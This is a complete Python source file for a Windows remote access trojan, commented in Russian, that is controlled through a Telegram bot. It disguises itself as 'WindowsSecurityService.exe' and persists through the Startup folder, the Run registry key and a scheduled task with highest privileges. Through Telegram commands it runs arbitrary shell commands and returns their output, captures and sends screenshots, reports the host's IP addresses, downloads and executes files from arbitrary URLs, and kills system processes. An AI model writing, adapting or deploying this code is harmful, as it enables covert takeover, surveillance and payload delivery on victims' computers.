
# rat_telegram_bot.py
# RAT (Remote Administration Tool) с управлением через Telegram бота
# Только для Windows

import os
import sys
import subprocess
import requests
import threading
import time
import shutil
import winreg
import socket
import psutil
import mss
import mss.tools
from telegram import Bot, Update
from telegram.ext import Application, CommandHandler, MessageHandler, filters, ContextTypes
import asyncio

# Конфигурация
BOT_TOKEN = "YOUR_BOT_TOKEN_HERE"  # Замените на ваш токен от BotFather
ALLOWED_USER_ID = 123456789  # Замените на ваш Telegram ID

# Пути
APP_DATA = os.environ.get('APPDATA')
STARTUP_FOLDER = os.path.join(os.environ.get('APPDATA'), 'Microsoft', 'Windows', 'Start Menu', 'Programs', 'Startup')
CURRENT_FILE = sys.argv[0]
TARGET_NAME = "WindowsSecurityService.exe"
TARGET_PATH = os.path.join(APP_DATA, TARGET_NAME)

def add_to_startup():
    """Добавление в автозагрузку через реестр и папку автозагрузки"""
    try:
        # Метод 1: Папка автозагрузки
        if not os.path.exists(os.path.join(STARTUP_FOLDER, TARGET_NAME)):
            shutil.copy2(CURRENT_FILE, os.path.join(STARTUP_FOLDER, TARGET_NAME))
        
        # Метод 2: Реестр (более надежно)
        key_path = r"Software\Microsoft\Windows\CurrentVersion\Run"
        with winreg.OpenKey(winreg.HKEY_CURRENT_USER, key_path, 0, winreg.KEY_SET_VALUE) as key:
            winreg.SetValueEx(key, "WindowsSecurityService", 0, winreg.REG_SZ, TARGET_PATH)
        
        # Метод 3: Планировщик задач
        schedule_script = f'''
        schtasks /create /tn "WindowsUpdateService" /tr "{TARGET_PATH}" /sc onlogon /f /rl HIGHEST
        '''
        subprocess.run(schedule_script, shell=True, capture_output=True)
        
        return True
    except Exception as e:
        return False

def get_public_ip():
    """Получение внешнего IP-адреса"""
    try:
        response = requests.get('https://api.ipify.org', timeout=5)
        return response.text
    except:
        try:
            response = requests.get('https://icanhazip.com', timeout=5)
            return response.text.strip()
        except:
            return "Не удалось получить IP"

def get_local_ip():
    """Получение локального IP-адреса"""
    try:
        hostname = socket.gethostname()
        local_ip = socket.gethostbyname(hostname)
        return local_ip
    except:
        return "127.0.0.1"

def take_screenshot():
    """Создание скриншота"""
    try:
        with mss.mss() as sct:
            screenshot = sct.shot(output="screenshot_temp.png")
            return screenshot
    except Exception as e:
        return None

def download_file(url, filename=None):
    """Скачивание файла по ссылке"""
    try:
        if not filename:
            filename = url.split('/')[-1]
            if not filename:
                filename = "downloaded_file"
        
        response = requests.get(url, stream=True, timeout=30)
        with open(filename, 'wb') as f:
            for chunk in response.iter_content(chunk_size=8192):
                f.write(chunk)
        return os.path.abspath(filename)
    except Exception as e:
        return None

def kill_process(process_name):
    """Завершение процесса по имени"""
    try:
        killed = []
        for proc in psutil.process_iter(['pid', 'name']):
            if proc.info['name'].lower() == process_name.lower():
                proc.kill()
                killed.append(proc.info['name'])
        return killed
    except Exception as e:
        return []

# Команды бота
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != ALLOWED_USER_ID:
        await update.message.reply_text("❌ Доступ запрещен")
        return
    await update.message.reply_text("✅ RAT активирован\nКоманды:\n/screenshot\n/cmd\n/calc\n/explorer\n/ip\n/download <url>\n/download_and_run <url>\n/kill_explorer\n/kill_svchost")

async def screenshot(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != ALLOWED_USER_ID:
        return
    await update.message.reply_text("📸 Делаю скриншот...")
    screenshot_path = take_screenshot()
    if screenshot_path:
        with open(screenshot_path, 'rb') as photo:
            await update.message.reply_photo(photo, caption="Скриншот выполнен")
        os.remove(screenshot_path)
    else:
        await update.message.reply_text("❌ Ошибка создания скриншота")

async def open_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != ALLOWED_USER_ID:
        return
    subprocess.Popen("cmd.exe", shell=True)
    await update.message.reply_text("✅ Командная строка открыта")

async def open_calc(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != ALLOWED_USER_ID:
        return
    subprocess.Popen("calc.exe")
    await update.message.reply_text("✅ Калькулятор открыт")

async def open_explorer(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != ALLOWED_USER_ID:
        return
    subprocess.Popen("explorer.exe")
    await update.message.reply_text("✅ Проводник открыт")

async def get_ip(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != ALLOWED_USER_ID:
        return
    local_ip = get_local_ip()
    public_ip = get_public_ip()
    hostname = socket.gethostname()
    await update.message.reply_text(f"🖥️ Хост: {hostname}\n🌐 Локальный IP: {local_ip}\n🌍 Публичный IP: {public_ip}")

async def download(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != ALLOWED_USER_ID:
        return
    if not context.args:
        await update.message.reply_text("❌ Использование: /download <url>")
        return
    url = context.args[0]
    await update.message.reply_text(f"⬇️ Скачиваю: {url}")
    file_path = download_file(url)
    if file_path:
        await update.message.reply_text(f"✅ Скачано: {file_path}")
    else:
        await update.message.reply_text("❌ Ошибка скачивания")

async def download_and_run(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != ALLOWED_USER_ID:
        return
    if not context.args:
        await update.message.reply_text("❌ Использование: /download_and_run <url>")
        return
    url = context.args[0]
    await update.message.reply_text(f"⬇️ Скачиваю и запускаю: {url}")
    file_path = download_file(url)
    if file_path and file_path.endswith('.exe'):
        subprocess.Popen([file_path], shell=True)
        await update.message.reply_text(f"✅ Скачано и запущено: {file_path}")
    elif file_path:
        await update.message.reply_text(f"✅ Скачано: {file_path}\n⚠️ Файл не .exe, не запущен")
    else:
        await update.message.reply_text("❌ Ошибка")

async def kill_explorer(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != ALLOWED_USER_ID:
        return
    killed = kill_process("explorer.exe")
    if killed:
        await update.message.reply_text("✅ Процесс explorer.exe завершен")
    else:
        await update.message.reply_text("❌ Процесс explorer.exe не найден")

async def kill_svchost(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != ALLOWED_USER_ID:
        return
    # ВНИМАНИЕ: Завершение svchost может вызвать нестабильность системы
    killed = kill_process("svchost.exe")
    if killed:
        await update.message.reply_text(f"⚠️ Завершено процессов svchost: {len(killed)}")
    else:
        await update.message.reply_text("❌ Процессы svchost не найдены")

async def cmd_execute(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != ALLOWED_USER_ID:
        return
    if not context.args:
        await update.message.reply_text("❌ Использование: /cmd <команда>")
        return
    command = ' '.join(context.args)
    try:
        result = subprocess.run(command, shell=True, capture_output=True, text=True, timeout=30)
        output = result.stdout if result.stdout else result.stderr
        if not output:
            output = "✅ Команда выполнена (нет вывода)"
        if len(output) > 4000:
            output = output[:4000] + "\n... (обрезано)"
        await update.message.reply_text(f"📟 {command}\n\n{output}")
    except subprocess.TimeoutExpired:
        await update.message.reply_text("⏰ Команда превысила время выполнения")
    except Exception as e:
        await update.message.reply_text(f"❌ Ошибка: {str(e)}")

def run_bot():
    """Запуск Telegram бота"""
    application = Application.builder().token(BOT_TOKEN).build()
    
    application.add_handler(CommandHandler("start", start))
    application.add_handler(CommandHandler("screenshot", screenshot))
    application.add_handler(CommandHandler("cmd", cmd_execute))
    application.add_handler(CommandHandler("calc", open_calc))
    application.add_handler(CommandHandler("explorer", open_explorer))
    application.add_handler(CommandHandler("ip", get_ip))
    application.add_handler(CommandHandler("download", download))
    application.add_handler(CommandHandler("download_and_run", download_and_run))
    application.add_handler(CommandHandler("kill_explorer", kill_explorer))
    application.add_handler(CommandHandler("kill_svchost", kill_svchost))
    
    application.run_polling()

def main():
    """Основная функция"""
    # Копируем в AppData и добавляем в автозагрузку
    if not os.path.exists(TARGET_PATH):
        try:
            shutil.copy2(CURRENT_FILE, TARGET_PATH)
        except:
            pass
    
    # Добавление в автозагрузку
    add_to_startup()
    
    # Запуск бота
    run_bot()

if __name__ == "__main__":
    main()